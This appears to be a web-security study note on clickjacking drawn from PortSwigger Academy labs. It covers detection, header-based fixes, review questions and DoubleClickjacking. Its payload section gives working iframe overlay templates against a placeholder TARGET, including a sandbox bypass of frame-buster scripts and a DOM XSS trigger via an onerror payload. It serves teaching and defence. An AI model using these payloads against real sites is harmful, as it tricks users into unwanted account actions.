# Clickjacking

[Back to index](../README.md) | Source: PortSwigger Web Security Academy, *Clickjacking*

Placeholder: `TARGET` is the vulnerable site.

## Description

The attacker loads the real site in a **transparent iframe** on top of a decoy page. The victim believes they are clicking on the decoy, but the click goes to the real site, with their session.

| | Clickjacking | CSRF |
| --- | --- | --- |
| Needs a click | Yes | No |
| CSRF token protects | **No**: the request comes from the real page | Yes |

## How to detect it

1. Look at the headers of pages with sensitive buttons:

| Header | Meaning |
| --- | --- |
| Neither of the two below | The page can be framed |
| `X-Frame-Options: DENY` or `SAMEORIGIN` | Protected |
| `Content-Security-Policy: frame-ancestors ...` | Protected, according to the list |
| `X-Frame-Options: ALLOW-FROM ...` | Ignored by modern browsers: treat it as unprotected |

2. Try loading it in an iframe from another origin while logged in.
3. Check whether the form can be filled with URL parameters.
4. Look for JavaScript that prevents framing (`if (top != self)`). It can often be avoided.

Burp includes **Clickbandit** (in the "Burp" menu), which records your clicks and creates the proof of concept.

## How to fix or prevent it

1. `Content-Security-Policy: frame-ancestors 'none'` or `'self'`, or a list of allowed sites. It is the recommended option and checks **all** parent frames.
2. `X-Frame-Options: DENY` or `SAMEORIGIN` too, for old browsers.
3. Do not rely on JavaScript.

Insufficient:

```html
<script>if (top !== self) top.location = self.location;</script>
```

Fixed (nginx):

```nginx
add_header Content-Security-Policy "frame-ancestors 'self'" always;
add_header X-Frame-Options "SAMEORIGIN" always;
```

Not from the Academy: `SameSite=Lax` or `Strict` cookies also stop most cases, because they are not sent in iframes from another site.

## Techniques and payloads

### 1. Base template

**When:** a page with a sensitive button can be framed.

Use `opacity: 0.1` to align it, and `0.0001` at the end:

```html
<style>
  iframe { position:relative; width:500px; height:700px; opacity:0.1; z-index:2; }
  div    { position:absolute; top:300px; left:60px; z-index:1; }
</style>
<div>Click me</div>
<iframe src="https://TARGET/profile"></iframe>
```

If the cursor becomes a hand over the decoy, it is aligned. Do not click if the action is destructive.

Lab: Basic clickjacking with CSRF token protection (Apprentice)

### 2. Form filled from the URL

**When:** the page fills in fields from its parameters.

```html
<iframe src="https://TARGET/profile?email=test@example.com"></iframe>
```

Lab: Clickjacking with form input data prefilled from a URL parameter (Apprentice)

### 3. Avoid an anti-frame script

**When:** the only protection is JavaScript.

**Identify:** the page leaves the iframe, or appears blank or with a warning.

```html
<iframe sandbox="allow-forms" src="https://TARGET/profile?email=test@example.com"></iframe>
```

`allow-forms` lets the form be sent, but scripts do not run. If the form needs JavaScript, use `allow-forms allow-scripts`, without `allow-top-navigation`.

Lab: Clickjacking with a frame buster script (Apprentice)

### 4. Trigger an XSS

**When:** a DOM XSS needs the victim to send a form. The click provides that interaction.

```html
<iframe src="https://TARGET/contact?name=<img src=1 onerror=print()>&email=a@example.com&subject=x&message=x#result"></iframe>
```

The `#id` moves the page to the area of the button, which helps to align it.

Lab: Exploiting clickjacking vulnerability to trigger DOM-based XSS (Practitioner)

### 5. Several clicks

**When:** the action asks for confirmation. Place one decoy per click:

```html
<style>
  iframe { position:relative; width:500px; height:700px; opacity:0.1; z-index:2; }
  .first, .second { position:absolute; z-index:1; }
  .first  { top:330px; left:50px; }
  .second { top:285px; left:225px; }
</style>
<div class="first">Click me first</div>
<div class="second">Click me next</div>
<iframe src="https://TARGET/profile"></iframe>
```

Lab: Multistep clickjacking (Practitioner)

## Beyond the Academy

Additions that do not come from the Academy.

### Check the headers of many pages

A site may protect the home page and forget the settings page:

```bash
S='SESSION'
for p in / /profile /settings /oauth/authorize; do
  printf '%s  ' "$p"
  curl -sI "https://TARGET$p" -H "Cookie: session=$S" \
    | grep -iE '^(x-frame-options|content-security-policy)' | tr -d '\r' | tr '\n' ' '
  echo; sleep 1
done
```

### Priority targets

- OAuth consent screens ("Allow access").
- Permission changes, invitations, account deletion and 2FA deactivation.
- Buttons that make payments.

### Is the session sent in the iframe?

If the session cookie is `Lax` (Chrome's default) or `Strict`, the iframe loads **without a session** when the attacker is on another site. For a realistic attack you need `SameSite=None`, a sibling subdomain, or a session that does not depend on cookies. This is the most frequent reason why a finding is not exploitable.

### DoubleClickjacking

A variant that does not use iframes, so `X-Frame-Options` and `frame-ancestors` do not stop it. The attacker asks for a double click: the first closes a window on top, and the second lands on the real page, which was underneath. Possible defence: keep sensitive buttons disabled until there is mouse movement or a key press on the page.

### Avoiding false positives

- A missing header, without a sensitive action on that page, is usually informative or not accepted by programs.
- Show the complete action with your own account, from another domain and with the current version of the browser.

## Review questions

Self-check questions on the causes, limits and defences of this topic. Click one to see its answer.

<details>
<summary>Why does a CSRF token not prevent clickjacking?</summary>

The request comes from the real page, with the real token. The attacker forges nothing: the victim clicks a legitimate button without seeing it.

</details>

<details>
<summary>Why is a frame-busting script not a reliable defence?</summary>

The attacker can load the page in an iframe with `sandbox="allow-forms"`. The script does not run, but the form still works. The control has to be in a header that the browser enforces, such as `frame-ancestors`.

</details>

<details>
<summary>What happens if a page sends both <code>X-Frame-Options</code> and <code>frame-ancestors</code>?</summary>

Browsers that support `frame-ancestors` ignore `X-Frame-Options`, so a weak policy cancels a strict header. `frame-ancestors` also has no effect in a `<meta>` tag: it must be sent as a header.

</details>

<details>
<summary>Why does DoubleClickjacking avoid both framing headers and <code>SameSite</code> cookies?</summary>

It uses windows, not frames, so the framing headers do not apply. The sensitive page is opened with top-level navigation, which includes `Lax` cookies. The defence has to be in the page, for example keeping the button disabled until there is a real user gesture.

</details>
